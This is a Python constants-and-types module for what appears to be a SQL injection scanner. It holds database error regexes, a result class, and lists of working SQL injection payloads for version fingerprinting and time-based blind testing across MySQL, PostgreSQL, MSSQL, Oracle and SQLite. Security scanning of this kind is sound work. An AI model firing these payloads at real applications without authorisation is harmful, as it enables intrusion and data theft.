"""
SQLi Detection Types and Constants.
"""
from typing import Dict, Any, List, Optional, NamedTuple
from datetime import datetime
from enum import Enum


class SQLiTechnique(Enum):
    """SQLi detection techniques."""
    ERROR_BASED = "error_based"
    BOOLEAN_BASED = "boolean_based"
    TIME_BASED = "time_based"
    UNION_BASED = "union_based"
    STACKED_QUERIES = "stacked_queries"
    OUT_OF_BAND = "out_of_band"


class DatabaseType(Enum):
    """Supported database types."""
    MYSQL = "mysql"
    POSTGRES = "postgres"
    MSSQL = "mssql"
    ORACLE = "oracle"
    SQLITE = "sqlite"
    GENERIC = "generic"
    NOSQL = "nosql"


class SQLPayload(NamedTuple):
    """Wrapper for SQLi payloads so callers can use payload.value."""
    value: str

class SQLiDetectionResult:
    """Class to represent SQL injection detection results."""

    def __init__(self, is_vulnerable: bool = False):
        self.is_vulnerable = is_vulnerable
        self.technique: Optional[SQLiTechnique] = None
        self.db_type: Optional[DatabaseType] = None
        self.confidence = 0
        self.evidence: List[str] = []
        self.payload: Optional[str] = None
        self.parameter: Optional[str] = None
        self.time_based_delay = 0
        self.response_diff = {}
        self.boolean_condition = False
        self.extracted_data: Optional[str] = None
        self.severity = "Medium"
        self.timestamp = datetime.now().isoformat()

    def to_dict(self) -> Dict[str, Any]:
        return {
            "is_vulnerable": self.is_vulnerable,
            "technique": self.technique.name if self.technique else None,
            "db_type": self.db_type.name if self.db_type else None,
            "confidence": self.confidence,
            "evidence": self.evidence,
            "payload": self.payload,
            "parameter": self.parameter,
            "time_based_delay": self.time_based_delay,
            "response_diff": self.response_diff,
            "boolean_condition": self.boolean_condition,
            "extracted_data": self.extracted_data,
            "severity": self.severity,
            "timestamp": self.timestamp,
        }

# Huge list of error patterns extracted from detector.py
ERROR_PATTERNS = [
    # MySQL errors
    r"sql syntax.*mysql",
    r"warning.*mysql_",
    r"valid mysql result",
    r"check the manual that corresponds to your mysql server version",
    r"mysqlclient\.",
    r"com\.mysql\.jdbc\.exceptions",
    r"you have an error in your sql syntax",
    r"supplied argument is not a valid mysql",
    r"mysql_fetch",
    r"mysql_num_rows",
    r"mysql_query\(\)",
    r"unknown column",
    # MSSQL errors
    r"unclosed quotation mark after the character string",
    r"quoted string not properly terminated",
    r"odbc sql server driver",
    r"microsoft ole db provider for odbc drivers",
    r"invalid column",
    r"conversion failed",
    r"invalid object name",
    r"must declare the scalar variable",
    # PostgreSQL errors
    r"postgresql.*error",
    r"pg_query\(\): query failed",
    r"unterminated quoted string",
    r"syntax error at or near",
    # SQLite errors
    r"sqlite/jdbcdriver",
    r"sqlite.*error",
    r"unable to open database file",
    # Generic database errors
    r"sqlstate",
    r"syntax error",
    r"fatal error",
    r"unexpected end of sql command",
    r"mariadb",
    r"column.*not found",
    r"table.*doesn't exist",
    r"ambiguous column name",
    r"db2 sql error:",
    r"database error",
    r"query failed",
    r"sql error",
    r"ora-\d{5}",  # Oracle errors
    r"error in your sql",
    r"sql command not properly ended",
    r"invalid query",
    r"error executing query",
    r"database query error",
]

DETECTION_THRESHOLDS = {
    "error_based": 45,
    "boolean_based": 70,
    "time_based": 50,
    "union_based": 65,
}

# ============================================================================
# DB-specific error patterns (categorized from ERROR_PATTERNS)
# ============================================================================

DB_ERROR_PATTERNS: Dict[DatabaseType, List[str]] = {
    DatabaseType.MYSQL: [
        r"sql syntax.*mysql",
        r"warning.*mysql_",
        r"valid mysql result",
        r"check the manual that corresponds to your mysql server version",
        r"mysqlclient\.",
        r"com\.mysql\.jdbc\.exceptions",
        r"you have an error in your sql syntax",
        r"supplied argument is not a valid mysql",
        r"mysql_fetch",
        r"mysql_num_rows",
        r"mysql_query\(\)",
        r"unknown column",
        r"mariadb",
    ],
    DatabaseType.MSSQL: [
        r"unclosed quotation mark after the character string",
        r"quoted string not properly terminated",
        r"odbc sql server driver",
        r"microsoft ole db provider for odbc drivers",
        r"invalid column",
        r"conversion failed",
        r"invalid object name",
        r"must declare the scalar variable",
    ],
    DatabaseType.POSTGRES: [
        r"postgresql.*error",
        r"pg_query\(\): query failed",
        r"unterminated quoted string",
        r"syntax error at or near",
    ],
    DatabaseType.SQLITE: [
        r"sqlite/jdbcdriver",
        r"sqlite.*error",
        r"unable to open database file",
    ],
    DatabaseType.ORACLE: [
        r"ora-\d{5}",
        r"sql command not properly ended",
    ],
    DatabaseType.GENERIC: [
        r"sqlstate",
        r"syntax error",
        r"fatal error",
        r"unexpected end of sql command",
        r"column.*not found",
        r"table.*doesn't exist",
        r"ambiguous column name",
        r"db2 sql error:",
        r"database error",
        r"query failed",
        r"sql error",
        r"error in your sql",
        r"invalid query",
        r"error executing query",
        r"database query error",
    ],
}

# ============================================================================
# DB fingerprinting payloads (version extraction)
# ============================================================================

DB_FINGERPRINT: Dict[DatabaseType, List[str]] = {
    DatabaseType.MYSQL: [
        "' AND 1=CONVERT(int,@@version)--",
        "' UNION SELECT @@version--",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
        "1' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    ],
    DatabaseType.POSTGRES: [
        "' AND 1=CAST(version() AS int)--",
        "' UNION SELECT version()--",
        "';SELECT version()--",
    ],
    DatabaseType.MSSQL: [
        "' AND 1=CONVERT(int,@@version)--",
        "' UNION SELECT @@version--",
        "';SELECT @@version--",
    ],
    DatabaseType.ORACLE: [
        "' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT banner FROM v$version WHERE ROWNUM=1))--",
        "' UNION SELECT banner FROM v$version WHERE ROWNUM=1--",
    ],
    DatabaseType.SQLITE: [
        "' UNION SELECT sqlite_version()--",
        "' AND 1=CAST(sqlite_version() AS int)--",
    ],
}

# ============================================================================
# Time-based blind payloads by technique
# ============================================================================

_TIME_BASED_PAYLOADS = [
    "' OR SLEEP(5)--",
    "' OR BENCHMARK(5000000,SHA1('test'))--",
    "'; WAITFOR DELAY '0:0:5'--",
    "' OR pg_sleep(5)--",
    "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    "1; WAITFOR DELAY '0:0:5'--",
    "' AND SLEEP(5) AND '1'='1",
    "') OR SLEEP(5)--",
    "' || pg_sleep(5)--",
    "1' AND RANDOMBLOB(500000000)--",
]


def get_payloads_by_technique(technique: SQLiTechnique) -> List[SQLPayload]:
    """
    Get payloads for a specific SQLi technique, wrapped as SQLPayload objects.

    Args:
        technique: The SQLi technique

    Returns:
        List of SQLPayload with .value attribute
    """
    if technique == SQLiTechnique.TIME_BASED:
        return [SQLPayload(value=p) for p in _TIME_BASED_PAYLOADS]

    # For other techniques, delegate to the main payloads module
    try:
        from src.scanners.sqli.payloads import get_payloads as _get_payloads, SQLiTechnique as _PT

        # Map detector technique enum -> payloads technique enum
        technique_map = {
            SQLiTechnique.ERROR_BASED: _PT.ERROR_BASED,
            SQLiTechnique.BOOLEAN_BASED: _PT.BOOLEAN_BLIND,
            SQLiTechnique.UNION_BASED: _PT.UNION_BASED,
            SQLiTechnique.STACKED_QUERIES: _PT.STACKED,
            SQLiTechnique.OUT_OF_BAND: _PT.OUT_OF_BAND,
        }
        mapped = technique_map.get(technique)
        if mapped:
            return [SQLPayload(value=p) for p in _get_payloads(technique=mapped)]
    except ImportError:
        pass

    return []


def get_payloads_by_db(db_type: DatabaseType) -> List[SQLPayload]:
    """
    Get fingerprinting payloads for a specific database type.

    Args:
        db_type: Target database type

    Returns:
        List of SQLPayload with .value attribute
    """
    raw = DB_FINGERPRINT.get(db_type, [])
    return [SQLPayload(value=p) for p in raw]
